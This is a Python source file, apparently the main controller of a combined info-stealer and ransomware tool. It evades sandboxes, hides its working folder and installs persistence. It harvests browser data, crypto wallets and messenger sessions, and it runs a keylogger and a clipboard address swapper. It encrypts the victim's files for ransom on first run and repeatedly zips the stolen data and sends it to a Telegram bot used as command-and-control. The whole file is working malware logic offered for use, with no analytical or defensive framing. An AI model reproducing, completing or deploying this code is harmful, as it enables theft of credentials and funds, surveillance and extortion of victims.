import os
import sys
import json
import time
import shutil
import random
import zipfile
import threading
from pathlib import Path

# bootstrap path
sys.path.insert(0, str(Path(__file__).resolve().parent))

from core.sysinfo import sysinfo
from core.stealth import is_sandboxed, sleep_jitter, hide_dir, hide_file
from core.crypto import aes_encrypt
from core.exfil import send_zip
from modules import browsers, wallets, grabber, clipper, keylogger, persistence, ransomware

ROOT = Path(__file__).resolve().parent
CONFIG = json.loads((ROOT / "config.json").read_text(encoding="utf-8"))

BOT_TOKEN   = CONFIG["bot_token"]
ADMIN_ID    = CONFIG["admin_id"]
C2_CHAT_ID  = CONFIG.get("c2_chat_id") or ADMIN_ID
INTERVAL    = CONFIG.get("collection_interval_min", 15) * 60
MAX_MB      = CONFIG.get("exfil_max_mb", 49)
WORK        = Path(os.getenv("TEMP", "C:\\Windows\\Temp")) / f"pdr_{os.getpid()}"

# ---------- per-run collector ----------
def _zip_dir(zip_path: Path, src: Path):
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for f in src.rglob("*"):
            if f.is_file():
                zf.write(f, f.relative_to(src))

def collect_once() -> Path | None:
    WORK.mkdir(parents=True, exist_ok=True)
    info = sysinfo()

    # 1. browsers
    try:
        browsers.collect()
    except Exception:
        pass

    # 2. wallets
    try:
        wallets.collect(WORK)
    except Exception:
        pass

    # 3. messenger sessions
    try:
        grabber.collect(WORK)
    except Exception:
        pass

    # 4. write sysinfo
    (WORK / "system.json").write_text(json.dumps(info, indent=2), encoding="utf-8")

    # 5. zip
    zip_path = WORK / f"pdr_{info['hwid']}_{int(time.time())}.zip"
    _zip_dir(zip_path, WORK)
    return zip_path

# ---------- background modules ----------
def start_persistent_modules():
    # clipper
    if CONFIG.get("clipper", {}).get("enabled"):
        try:
            c = clipper.Clipper(CONFIG["clipper"]["addresses"])
            c.start()
        except Exception:
            pass
    # keylogger
    try:
        kl = keylogger.Keylogger(WORK / "keylog.txt")
        kl.start()
    except Exception:
        pass

def start_ransomware():
    if not CONFIG.get("ransom", {}).get("enabled"):
        return
    try:
        from Crypto.Random import get_random_bytes
        master = get_random_bytes(32)
        # store master in WORK for the bot to retrieve (bot on victim side? no)
        # Actually: we ship master encrypted to C2 via core.exfil, the bot has key.
        (WORK / ".master").write_bytes(aes_encrypt(master))
        username = BOT_TOKEN.split(":")[0]
        ransomware.run(master, sysinfo()["hwid"], f"pdr_{username}_bot", WORK)
    except Exception:
        pass

# ---------- loop ----------
def loop():
    # initial delay
    sleep_jitter(3, 8)
    first = True
    while True:
        try:
            if not first:
                # rotate working dir every cycle
                shutil.rmtree(WORK, ignore_errors=True)
            first = False
            zip_path = collect_once()
            if zip_path and zip_path.exists():
                send_zip(BOT_TOKEN, C2_CHAT_ID, sysinfo()["hwid"], zip_path, MAX_MB)
                zip_path.unlink(missing_ok=True)
            shutil.rmtree(WORK, ignore_errors=True)
        except Exception:
            pass
        time.sleep(INTERVAL + random.randint(0, 120))

def main():
    if is_sandboxed():
        sys.exit(0)

    # hide work dir
    WORK.mkdir(parents=True, exist_ok=True)
    hide_dir(WORK)

    # persistence
    try:
        persistence.install_all()
    except Exception:
        pass

    # background modules
    start_persistent_modules()

    # ransomware on first run only
    marker = Path(os.getenv("LOCALAPPDATA", "C:\\")) / ".pdr_done"
    if not marker.exists():
        start_ransomware()
        marker.write_text("1")

    # main loop (daemon)
    t = threading.Thread(target=loop, daemon=False)
    t.start()
    t.join()

if __name__ == "__main__":
    main()
